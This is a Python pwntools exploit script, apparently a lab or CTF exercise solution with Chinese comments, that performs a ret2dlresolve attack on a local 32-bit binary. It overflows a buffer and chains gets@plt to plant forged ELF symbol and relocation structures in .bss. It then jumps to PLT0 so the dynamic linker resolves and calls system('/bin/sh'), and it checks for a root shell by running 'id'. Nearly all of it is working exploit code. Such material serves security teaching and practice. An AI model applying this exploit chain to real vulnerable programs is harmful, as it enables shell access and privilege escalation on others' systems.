#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2dlresolve —— 实验 2A 附加题（ctf-wiki 高级 ROP）
思路：不泄漏 libc 地址，而是伪造 Elf32_Sym / Elf32_Rel 与字符串 "system"，
      把 reloc 下标指到伪造结构上，再跳 PLT0，让动态链接器
      _dl_runtime_resolve 自己把 "system" 解析出来并调用。
步骤：1) gets(fake_data) 把伪造结构写进 .bss
      2) 跳 PLT0，参数 = 伪造的 reloc 下标
      3) 链接器解析 system 后调用 system("/bin/sh")
运行：python3 dlresolve.py [-i]
"""
import os
import sys
from pwn import *

HERE = os.path.dirname(os.path.abspath(__file__))
TARGET = os.path.normpath(os.path.join(HERE, '..', 'targets', 'dlresolve'))

context(log_level='info', arch='i386', os='linux')
elf = ELF(TARGET, checksec=False)

OFFSET = 108

def main():
    plt0 = elf.get_section_by_name('.plt').header.sh_addr
    gets_plt = elf.plt['gets']
    pop_ebx = next(elf.search(asm('pop ebx; ret')))

    # pwntools 负责按 i386 的 Elf32_Sym / Elf32_Rel 布局拼出伪造结构
    dl = Ret2dlresolvePayload(elf, symbol='system', args=['/bin/sh'])
    fake = dl.data_addr
    binsh = fake + dl.payload.find(b'/bin/sh')

    log.info('plt0        = %#x', plt0)
    log.info('gets@plt    = %#x', gets_plt)
    log.info('伪造结构     = %#x  (%d 字节)', fake, len(dl.payload))
    log.info('reloc index = %#x', dl.reloc_index)
    log.info('"/bin/sh"   = %#x', binsh)

    p = process(TARGET)
    p.recvuntil(b'challenge!\n')

    # [108 填充]
    # gets(fake)            -> 伪造结构落到 .bss
    # PLT0 + reloc_index    -> 链接器解析
    # 占位返回地址 + binsh  -> system 的参数
    payload = flat(
        b'A' * OFFSET,
        gets_plt, pop_ebx, fake,
        plt0, dl.reloc_index, 0xdeadbeef, binsh,
    )
    p.sendline(payload)
    p.sendline(dl.payload)     # 这一行被 gets 读进 fake 处

    if '-i' in sys.argv:
        p.interactive()
        return

    sleep(0.3)   # 等 shell 起来：gets 会预读 stdin，立刻发命令可能被吞掉
    p.sendline(b'echo PWNED_dlresolve; id; echo DONE_dlresolve')
    out = p.recvuntil(b'DONE_dlresolve', timeout=5)
    print(out.decode('utf-8', 'replace').strip())
    assert b'uid=0' in out
    log.success('ret2dlresolve 利用成功')

if __name__ == '__main__':
    main()
